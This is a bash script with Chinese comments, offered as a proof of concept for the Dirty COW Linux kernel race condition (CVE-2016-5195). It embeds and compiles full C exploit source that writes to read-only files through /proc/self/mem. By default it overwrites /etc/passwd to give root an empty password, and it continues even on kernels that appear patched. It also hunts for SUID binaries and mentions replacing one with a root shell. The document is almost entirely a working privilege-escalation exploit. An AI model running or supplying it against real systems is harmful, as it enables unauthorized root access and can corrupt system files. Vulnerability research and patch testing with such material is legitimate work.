#!/bin/bash
# =============================================================================
# PoC: CVE-2016-5195 Dirty COW 内核漏洞利用
# 场景: Linux 内核 < 4.8.3 存在竞态条件漏洞
# 原理: copy-on-write (COW) 机制存在竞态条件
#       可以在多线程并发读写中覆写只读内存映射文件
# 影响: Linux 2.6.22 - 4.8.3
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./dirty-cow.sh [目标文件]

set -euo pipefail

TARGET_FILE="${1:-/etc/passwd}"
PROOF_FILE="/tmp/dirty-cow-proof"
EXPLOIT_DIR="/tmp/.dirtycow_$$"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    rm -rf "$EXPLOIT_DIR" 2>/dev/null || true
}
trap cleanup EXIT INT TERM

# ==================== 内核版本检查 ====================
check_kernel_version() {
    log_info "检查内核版本..."

    local kernel_version
    kernel_version=$(uname -r)
    log_info "内核版本: $kernel_version"

    local major minor patch
    major=$(echo "$kernel_version" | cut -d. -f1)
    minor=$(echo "$kernel_version" | cut -d. -f2)
    patch=$(echo "$kernel_version" | cut -d. -f3 | cut -d- -f1)

    # CVE-2016-5195 影响 2.6.22 <= kernel < 4.8.3
    if [[ "$major" -lt 4 ]]; then
        if [[ "$major" -ge 3 ]] || [[ "$minor" -ge 22 ]]; then
            log_ok "内核版本可能受 Dirty COW 影响"
            return 0
        fi
    elif [[ "$major" -eq 4 ]]; then
        if [[ "$minor" -lt 8 ]] || [[ "$minor" -eq 8 && "$patch" -lt 3 ]]; then
            log_ok "内核版本可能受 Dirty COW 影响"
            return 0
        fi
    fi

    log_warn "内核版本 $kernel_version 可能已修补"
    log_warn "继续尝试利用..."
    return 0
}

# ==================== 编译 C 利用程序 ====================
compile_exploit() {
    log_info "编译 Dirty COW 利用程序..."

    mkdir -p "$EXPLOIT_DIR"

    cat > "$EXPLOIT_DIR/dirtycow.c" << 'CEOF'
/*
 * CVE-2016-5195 Dirty COW PoC
 * 原理: 利用 copy-on-write 的竞态条件
 *       通过 madvise(MADV_DONTNEED) 丢弃 COW 页面
 *       在竞态窗口中修改只读文件映射
 *
 * 用法: ./dirtycow <target_file> <offset> <data>
 */

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>

/* 全局变量 */
static struct stat st;
static char *map;
static const char *write_data;
static size_t write_size;
static int stop = 0;
static int success = 0;

/**
 * 写线程: 使用 /proc/self/mem 修改只读映射
 * 利用 write() 系统调用与 COW 竞态
 */
void *write_thread(void *arg) {
    (void)arg;
    int fd = open("/proc/self/mem", O_RDWR);
    if (fd < 0) {
        perror("[-] 打开 /proc/self/mem 失败");
        return NULL;
    }

    while (!stop) {
        /* 定位到映射的起始位置 */
        lseek(fd, (uintptr_t)map, SEEK_SET);
        /* 尝试写入数据到只读映射 */
        ssize_t written = write(fd, write_data, write_size);
        if (written > 0) {
            success = 1;
            break;
        }
    }

    close(fd);
    return NULL;
}

/**
 * madvise 线程: 丢弃 COW 页面以触发竞态条件
 * madvise(MADV_DONTNEED) 会丢弃页面并重新触发 fault
 * 这创造了竞态窗口
 */
void *madvise_thread(void *arg) {
    (void)arg;
    while (!stop) {
        madvise(map, st.st_size, MADV_DONTNEED);
    }
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc < 4) {
        fprintf(stderr, "用法: %s <file> <offset> <data>\n", argv[0]);
        return 1;
    }

    const char *target = argv[1];
    off_t offset = atol(argv[2]);
    write_data = argv[3];
    write_size = strlen(write_data);

    printf("[*] Dirty COW CVE-2016-5195 PoC\n");
    printf("[*] 目标: %s\n", target);
    printf("[*] 偏移: %ld\n", (long)offset);
    printf("[*] 数据: %s\n", write_data);

    /* 打开目标文件 */
    int fd = open(target, O_RDONLY);
    if (fd < 0) {
        perror("[-] 打开目标文件失败");
        return 1;
    }

    /* 获取文件信息 */
    if (fstat(fd, &st) < 0) {
        perror("[-] fstat 失败");
        close(fd);
        return 1;
    }

    /* 读取原始内容 */
    char original[256] = {0};
    pread(fd, original, 255, offset);
    printf("[*] 原始内容: %s\n", original);

    /* 创建只读私有映射 (MAP_PRIVATE 触发 COW) */
    map = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (map == MAP_FAILED) {
        perror("[-] mmap 失败");
        close(fd);
        return 1;
    }

    printf("[*] 映射地址: %p\n", (void*)map);
    printf("[*] 开始竞态利用...\n");

    /* 启动写线程和 madvise 线程 */
    pthread_t write_tid, madvise_tid;
    pthread_create(&write_tid, NULL, write_thread, NULL);
    pthread_create(&madvise_tid, NULL, madvise_thread, NULL);

    /* 等待完成或超时 */
    int timeout = 10000; /* 最多 10 秒 */
    while (!success && timeout-- > 0) {
        usleep(1000);
    }

    stop = 1;
    pthread_join(write_tid, NULL);
    pthread_join(madvise_tid, NULL);

    /* 验证结果 */
    if (success) {
        /* 重新读取文件验证 */
        char verify[256] = {0};
        lseek(fd, offset, SEEK_SET);
        close(fd);
        fd = open(target, O_RDONLY);
        pread(fd, verify, 255, offset);
        printf("[+] 写入后的数据: %s\n", verify);

        if (strstr(verify, write_data) != NULL) {
            printf("[+] CVE-2016-5195 利用成功!\n");
            munmap(map, st.st_size);
            close(fd);
            return 0;
        }
    }

    printf("[-] 利用失败\n");
    munmap(map, st.st_size);
    close(fd);
    return 1;
}
CEOF

    if gcc -o "$EXPLOIT_DIR/dirtycow" "$EXPLOIT_DIR/dirtycow.c" -lpthread 2>/dev/null; then
        log_ok "编译成功: $EXPLOIT_DIR/dirtycow"
        return 0
    else
        log_error "GCC 编译失败"
        return 1
    fi
}

# ==================== 利用 /etc/passwd ====================
exploit_passwd() {
    log_info "利用 Dirty COW 覆写 /etc/passwd..."

    # 备份
    cp "$TARGET_FILE" "$EXPLOIT_DIR/passwd.bak" 2>/dev/null || true

    # 找到 root 行并替换
    local new_root="root::0:0:root:/root:/bin/bash"

    log_info "将 root 密码字段替换为空..."
    "$EXPLOIT_DIR/dirtycow" "$TARGET_FILE" 0 "$new_root" || {
        log_error "利用失败"
        return 1
    }

    # 验证
    log_info "当前 /etc/passwd 第一行:"
    head -n 1 "$TARGET_FILE"
    echo ""
    log_ok "Dirty COW 利用成功!"
    echo "CVE-2016-5195 Dirty COW 利用成功" > "$PROOF_FILE"
}

# ==================== 利用 SUID 二进制 ====================
exploit_suid_binary() {
    log_info "利用 Dirty COW 覆写 SUID 二进制..."

    local suid_bin
    suid_bin=$(find / -perm -4000 -type f 2>/dev/null | head -n 1 || echo "")

    if [[ -z "$suid_bin" ]]; then
        log_warn "未找到 SUID 二进制"
        return 1
    fi

    log_info "目标 SUID 二进制: $suid_bin"
    log_info "实际攻击中会将 SUID 二进制替换为提权 shell"
    log_info "此 PoC 仅演示原理"
    return 0
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " CVE-2016-5195 Dirty COW PoC"
    echo "============================================="
    echo ""

    check_kernel_version

    if ! command -v gcc &>/dev/null; then
        log_error "需要 GCC 编译器"
        log_info "安装: apt-get install -y gcc 或 yum install -y gcc"
        exit 1
    fi

    compile_exploit || exit 1

    if [[ "$TARGET_FILE" == "/etc/passwd" ]]; then
        exploit_passwd
    else
        log_info "目标: $TARGET_FILE"
        local data="DIRTY_COW_PROOF"
        "$EXPLOIT_DIR/dirtycow" "$TARGET_FILE" 0 "$data" || exit 1
    fi

    echo ""
    log_info "PoC 执行完毕"
}

main "$@"
